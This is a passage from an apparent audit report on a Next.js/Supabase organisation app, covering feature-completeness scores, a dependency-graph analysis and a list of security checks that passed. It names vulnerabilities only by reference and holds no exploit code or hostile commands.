| Public events | 85 | Opt-in + QR check-in work; no calendar export |
| Committees & progress | 80 | External reviewer token page exists; no bulk term rollover |
| Office requests | 86 | Full flow; support comments |
| Bug reports | 84 | Full flow; no attachment |
| Projects / groups | 84 | Guard path mismatch (§20); member approval flow complete |
| Directory | 82 | 250 ms debounce triggers a full 4-query RSC render per keystroke burst (`directory-search.tsx:33-46`) |
| Admin / accounts | 88 | §6 CSV injection; §19 audit truncation; no bulk role change |
| Platform / multi-org | 55 | Console + seats + flags exist; no org switch UX beyond a `<select>`, no cross-org reporting |
| Reports & exports | 76 | §5, §6, no export audit row, no scheduled export |
| Email | 66 | §8 dispatcher broken on the deployed layout; no bounce/complaint UI |
| PWA / push | 72 | SW correct (`public/sw.js`), but no event triggers push (`AS-BUILT.md:51`) |
| Search / command palette | 5 | `kbd.tsx` is the only artefact |
| Conferences | 0 | Permissions and a protected prefix with no route |
| Delegation | 20 | Table + `mayDecide` helper, no screen |
| Publication tracking | 0 | — |

**Overall: ~82 %** for the deployed single-org CQST scope; **~55 %** against
`docs/REQUIREMENTS_CQST_NEXT.md` (multi-org, conferences, publication, search).

---

## Graph insight (`graphify-out/GRAPH_REPORT.md`, 2026-12-13)

3 834 nodes, 12 782 edges, 153 communities, 27 thin ones omitted. Read against the code:

- **God nodes are factories, not domains.** `createClient()` (281 edges), `createAdminClient()` (210),
  `requirePageAccess()` (180), `getSession` (138), `hasAnyRole()` (117). There is no repository layer: data
  access is inlined into pages and actions, which is exactly why §17's duplication and §18's 14-query page
  are possible. `createAdminClient` at 210 edges is the graph's real warning — 210 import sites can bypass
  RLS, and §2/§5 are both instances of that.
- **Cohesion 0.02 (Community 1) and 0.05 (Community 0)** are the database type file and the calendar/page
  cluster. The first is a generated 61 KB `types/database.ts` dump; the second means the calendar page,
  its grid components and its formatters are only linked by "all imported by `calendar/page.tsx`" — nothing
  shared. Both confirm the missing layer above.
- **Betweenness:** `next` (0.143) and `createClient` (0.097) as cross-community bridges is the signature of
  a route-per-feature app; every community spans RSC → action → table with no shared service. That is a
  design fact, not a defect, but it explains why a timezone helper exists in four places (§3).
- **Knowledge gaps:** 5 isolated nodes are literal strings — `DEBIAN_FRONTEND` ×2 (shell script),
  `RFC-8601`, `RFC-3501`, `RFC-5322` (doc comments). No orphan *code* node is flagged, which undercounts:
  the graph resolves symbols, and my own scan found 5 unrendered components (§22) plus a dead `config`
  export that the graph links to nothing. Treat graph orphans as a floor.
- **Surprising connections worth acting on:** `checkApproverAuthority() --indirect_call--> isRoleKey()`
  (the email action path reaches RBAC through a type guard) and `DELETE() --calls--> createClient()` in
  `api/push/subscribe` (a public-shaped route creating a user client) — both are places where the
  boundary is thinner than the file layout suggests.
- **Suggested questions the graph cannot answer:** the thin communities align exactly with the
  `nav-config`/`copy`/`format` triads that repeat per feature (`components/*/copy.ts`, `format.ts`,
  `status.ts`). Those are the files to merge before the next feature, not after.

---

## Verified safe (adversarial checks that came back clean)

- **No hydration mismatch found.** Every client-side date format pins `timeZone` (`notification-list.tsx:30-37`,
  `kanban-board.tsx:204`), `InstallBanner` uses `useSyncExternalStore` with a server snapshot
  (`install-banner.tsx:33-58`), and `claim-form`'s `Math.random()` runs in a click handler
  (`claim-form.tsx:48-52,374`), not in render. The remaining time bugs (§3) are server-rendering bugs, not
  hydration bugs — fixing them is a formatting change, not a client/server split.
- **SpreadsheetML exports do not evaluate formulas** (`ss:Type="String"`, three route files). Only the CSV
  path is injectable (§6).
- **The public approval-chain verifier is correct.** `verify/[token]/page.tsx:78-136` reproduces
  `app.approval_signature()` including the duplicated `p_prev` term and the `coalesce`-before-`concat_ws`
  NULL behaviour; `^[0-9a-f]{32}$` gates the service-role lookup before the query (`:24,175-176`) and the
  page exposes initials only.
- **The service worker cannot leak a session.** `public/sw.js:54-73` refuses `_next/`, `/api/`, `/auth/`,
  uses network-first for navigations, and caches only the offline shell and icons.
- **No secret is in the client graph.** `lib/supabase/client.ts` reads only `NEXT_PUBLIC_*`;
  `.env.local` is git-ignored and untracked; `.dockerignore:11-13` excludes `.env.*` while keeping
  `.env.example`.
- **The org cookie grants nothing.** `lib/org.ts:95-114` re-resolves the code against live membership rows,
  and every query is org-scoped by RLS (`0045`/`0050`).
- **Audit-filter injection is handled** (`queries/audit.ts:62-65` escapes `% _ * \`).
- **The notification fan-out action is properly gated.** `server/actions/notifications.ts` is a `'use server'`
  module, so all nine exports are callable endpoints — but `createNotificationsForRecipients` checks
  super-admin/office/chair (`:318-329`), active status (`:331-333`) and a Zod schema (`:335-341`), and
  `enqueueDigestItem` can only write to the caller (`:264-285`). The surface is wider than the intent
  (internal helpers are endpoints too), but not a hole.
- **No `dangerouslySetInnerHTML` anywhere in `src`**; email bodies are escaped server-side
  (`lib/escape-html.ts`), and `escapeXml` strips control characters before escaping.
- **Session/`session.ts` role filtering is live-grant aware** (`:154-161`) and deduped.
